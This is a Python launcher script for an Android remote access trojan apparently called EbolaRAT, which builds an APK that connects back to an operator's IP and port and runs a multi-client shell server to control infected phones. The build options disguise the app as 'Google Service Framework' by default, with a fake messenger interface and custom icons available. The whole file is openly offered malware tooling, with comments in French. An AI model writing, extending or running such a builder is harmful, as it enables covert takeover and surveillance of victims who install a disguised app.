#!/usr/bin/python
# -*- coding: utf-8 -*-

from utils import *
import argparse
import errno
import sys
import platform

from multiclient_server import MultiClientServer, DEFAULT_HOST, DEFAULT_PORT

clearDirec()

#    ______        ___     ___     _____    ___    ____    ________
#   / ____/       / _ |   / _ |   / __ |  / _ |  / __ \  /  __  __/
#  / __/         / / / | / / / | | |_/ | / / / | | |_/ / /  / /  /
# / /___        / /_/ | / /_/ | |  __  / /_/ | | _, _/ / / /__ 
#/_____/       \______/ \____/  |_| |_| \____/ |_| |_|  /_/  /____/
#                        - By stevolkov


parser = argparse.ArgumentParser(usage="%(prog)s [--build] [--shell] [-i <IP> -p <PORT> -o <apk name>] [--app-name <name>] [--app-icon <image>] [--ui classic|messenger] [--legacy]")
parser.add_argument('--build', help='For Building the apk', action='store_true')
parser.add_argument('--shell', help='For getting the Interpreter (multi-client by default)', action='store_true')
parser.add_argument('--legacy', help='Use legacy mono-client shell (get_shell)', action='store_true')
parser.add_argument('-i', '--ip', metavar="<IP>", type=str,
                    help='Build: IP/host du serveur. Shell: adresse locale d\'ecoute (defaut 0.0.0.0)')
parser.add_argument('-p', '--port', metavar="<Port>", type=str,
                    help='Build: port du serveur. Shell: port local d\'ecoute (defaut 3389)')
parser.add_argument('-o', '--output', metavar="<Apk Name>", type=str, help='Enter the apk Name')
parser.add_argument('-icon', '--icon', help='Visible Icon', action='store_true')
parser.add_argument('--app-name', metavar="<NAME>", type=str,
                    help="Build: nom affiche de l'application (defaut: Google Service Framework)")
parser.add_argument('--app-icon', metavar="<IMAGE>", type=str,
                    help='Build: icone personnalisee (PNG/JPG) pour tous les lanceurs')
parser.add_argument('--ui', metavar="<UI>", choices=['classic', 'messenger'], default=None,
                    help='Build: interface de lancement (classic par defaut, messenger = fausse messagerie)')
parser.add_argument('--token', metavar="<TOKEN>", type=str,
                    help='Shared secret attendu dans hello (defaut: env EBOLARAT_TOKEN)')
args = parser.parse_args()


def _parse_port(value, default):
    try:
        port = int(value) if value else int(default)
        if port < 1 or port > 65535:
            raise ValueError("port hors plage 1..65535")
        return port
    except ValueError as e:
        print(stdOutput("error") + f"\033[1mPort invalide: {value} ({e})\033[0m")
        sys.exit(1)


def _print_bind_error(host, port, e):
    print(stdOutput("error") + f"\033[1mImpossible d'ecouter sur {host}:{port}: {e}\033[0m")
    code = getattr(e, "errno", None)
    if code in (errno.EADDRNOTAVAIL, 10049):
        print(stdOutput("info") +
              "Cette IP n'appartient pas a une interface locale (frequent sur un VPS "
              "derriere NAT). Ecoutez toutes les interfaces avec -i 0.0.0.0 "
              "(ou omettez -i).")
    elif code in (errno.EADDRINUSE, 10048):
        print(stdOutput("info") +
              "Port deja utilise : un autre serveur tourne peut-etre encore sur ce port.")
    elif code in (errno.EACCES, 10013):
        print(stdOutput("info") +
              "Acces refuse : port reserve (<1024) ou bloque par une politique locale.")


if float(platform.python_version()[:3]) < 3.6 and float(platform.python_version()[:3]) > 3.8:
    print(stdOutput("error") + "\033[1mPython version should be between 3.6 to 3.8")
    sys.exit()

if args.build:
    icon = True if args.icon else None
    if args.ip and args.port:
        if not build(args.ip, args.port, args.output, icon=icon, token=args.token,
                     app_name=args.app_name, app_icon=args.app_icon, ui=args.ui):
            sys.exit(1)
    else:
        print(stdOutput("error") + "\033[1mArguments Missing")

if args.shell:
    if args.legacy:
        if args.ip and args.port:
            print(stdOutput("warning") + "\033[1mMode legacy mono-client active\033[0m")
            get_shell(args.ip, args.port)
        else:
            print(stdOutput("error") + "\033[1mArguments Missing\033[0m")
    else:
        # [FIX] en mode multi-client, -i est l'adresse locale d'ecoute : par defaut
        # 0.0.0.0 (toutes interfaces, necessaire sur un VPS) et port 3389.
        host = args.ip if args.ip else DEFAULT_HOST
        port = _parse_port(args.port, DEFAULT_PORT)
        server = MultiClientServer(host=host, port=port, auth_token=args.token)
        try:
            server.start()
        except OSError as e:
            _print_bind_error(host, port, e)
            sys.exit(1)
        try:
            server.cli_loop()
        except KeyboardInterrupt:
            print("\n" + stdOutput("info") + "Arret demande par l'utilisateur")
        finally:
            server.stop()
